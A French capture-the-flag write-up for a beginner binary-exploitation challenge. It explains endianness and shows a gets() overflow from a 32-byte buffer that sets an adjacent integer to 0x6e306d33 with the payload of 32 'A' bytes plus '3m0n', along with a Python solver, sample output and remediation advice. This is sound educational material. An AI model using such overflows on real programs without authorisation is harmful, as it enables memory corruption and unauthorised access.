---
title: "Magic Number"
platform: "L3m0nCTF 2026"
category: "pwn"
difficulty: "Easy"
os: "—"
date: 2026-12-01
author: "kadohack12"
author_github: "kadohack12"
tags: [l3m0nctf-2026, pwn, beginner]
status: published
---

# Magic Number

| | |
|---|---|
| **Catégorie** | Binary Exploitation (pwn) |
| **Difficulté** | Easy |
| **Points** | 100 |
| **Tags** | Hexadecimal, Endianness, Precise overwrites, Escape sequences |
| **Lien** | https://beginner.l3m0nctf.xyz/c/magic-number |
| **Drapeau** | `L3m0n{...}` |

---

## 1. Énoncé

> Cette fois, déborder ne suffit pas : le secret doit valoir un nombre exact.
>
> Le Spellbook a un buffer `spell` de **32 octets**, suivi de `unsigned int secret`.
> Le livre brille seulement si `secret == 0x6e306d33`.

## 2. Concepts

### 2.1 Hexadécimal

Deux chiffres hexadécimaux = un octet. `0x6e306d33` est un `int` de 4 octets :
`6e`, `30`, `6d`, `33`.

### 2.2 Endianness (boutisme)

Un nombre de 4 octets stocké en mémoire peut être ordonné de deux façons :

- **Big-endian** : octet de poids fort d'abord (`6e 30 6d 33`) ;
- **Little-endian** : octet de poids faible d'abord (`33 6d 30 6e`).

x86/x86-64 (Intel/AMD) est **little-endian**. C'est le cas du binaire et du lab.

Règle pratique : pour écrire `0x6e306d33` en mémoire little-endian, on prend les
octets dans l'ordre `33 6d 30 6e`.

### 2.3 Notation `\xNN`

Les octets non imprimables s'écrivent `\x` + deux chiffres hex.
Ici, coup de chance : `0x33 0x6d 0x30 0x6e` correspondent aux caractères
imprimables **`3` `m` `0` `n`**.

## 3. Analyse de la source

```c
struct {
    char         spell[32];   // offset 0
    unsigned int secret;      // offset 32
} book;

book.secret = 0;
gets(book.spell);             // aucune limite

if (book.secret == 0x6e306d33) {
    print_flag();
}
```

Disposition mémoire :

```
offset 0                          32         36
       +--------------------------+----------+
       | spell[32]                | secret   |
       +--------------------------+----------+
```

## 4. Résolution

### 4.1 Construire le payload

```
padding : 32 octets (par ex. 'A' = 0x41)
valeur  : 0x6e306d33 en little-endian = 33 6d 30 6e = "3m0n"
```

Soit :

```
"AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA" + "3m0n"
```

(36 octets au total ; le `\0` ajouté par `gets()` tombe après `secret`, sans
l'écraser.)

En Python avec `struct` (équivalent de `p32` de pwntools) :

```python
import struct
payload = b"A" * 32 + struct.pack("<I", 0x6e306d33)
# -> b'AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA3m0n'
```

### 4.2 Exécution locale

```bash
$ python3 solve.py
payload = b'AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA3m0n'
The Wizard's Spellbook. Speak your spell:
secret = 0x6e306d33
The magic number! The spellbook glows...
Here is your flag: L3m0n{...}
```

> En local, un fichier `flag.txt` doit être présent à côté du binaire (fourni
> dans ce dossier).

### 4.3 Via le lab en ligne

Le visualiseur envoie le payload à `POST /lab/pwn/magic/run` (JSON `{"input": ...}`)
et interprète les séquences `\xNN`. Réponse (sauvegardée dans
`lab_response.json`) :

```json
{
  "var": 1848667443,
  "var_hex": "0x6e306d33",
  "win": true,
  "flag": "L3m0n{...}"
}
```

```bash
python3 solve.py --remote
```

### 4.4 Vérification du format

```
L3m0n{...}
         └────────── 32 hex ──────────┘
```

## 5. Drapeau

```
L3m0n{...}
```

## 6. Ce qu'il faut retenir

- Un overflow **précis** permet d'écrire une valeur exacte dans une variable
  voisine, pas seulement de la rendre non nulle.
- Il faut respecter l'**endianness** de la machine (little-endian sur x86).
- `\xNN` permet d'écrire des octets non imprimables.
- `p32()` (pwntools) ou `struct.pack("<I", ...)` font le packing little-endian.
- Attention au `\0` ajouté par `gets()` : il ne doit pas tomber dans la cible.

## 7. Remédiation

- Remplacer `gets()` par `fgets(buf, sizeof buf, stdin)`.
- Ne jamais placer une variable de contrôle (`secret`, `is_admin`) juste après
  un buffer utilisateur.
- Compiler avec `-fstack-protector-strong`, `-D_FORTIFY_SOURCE=2`, PIE, NX.
- Valider la longueur des entrées avant toute copie.
